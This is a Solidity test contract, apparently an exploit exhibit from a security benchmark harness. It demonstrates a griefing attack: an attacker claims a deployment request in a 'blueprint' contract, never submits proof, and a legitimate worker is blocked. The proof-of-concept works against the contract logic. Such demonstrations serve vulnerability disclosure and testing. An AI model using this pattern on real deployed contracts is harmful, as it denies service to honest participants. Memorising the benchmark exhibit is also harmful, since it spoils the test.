// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L02_r1 is ExhibitHarness {
    address constant LEGIT_WORKER = address(0xB0B);
    address constant ATTACKER = address(0xBAD);

    function _makeRequest(bytes32 pid, string memory prop) private returns (bytes32) {
        return blueprint.createProjectIDAndDeploymentRequest(pid, prop, "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");
        bytes32 r1 = _makeRequest(p1, "proposal-1");
        bytes32 r2 = _makeRequest(p2, "proposal-2");

        // Probe before: legitimate worker claims a fresh request successfully.
        bytes memory d1 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, r1);
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), d1);
        assertTrue(okBefore, "legit worker should claim before attack");

        // Attacker claims the second request and never submits proof.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(p2, r2);

        // Probe after: legitimate worker tries to claim the fresh request, now blocked.
        bytes memory d2 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, r2);
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), d2);
        assertFalse(okAfter, "legit worker should be blocked after attacker claim");
    }
}
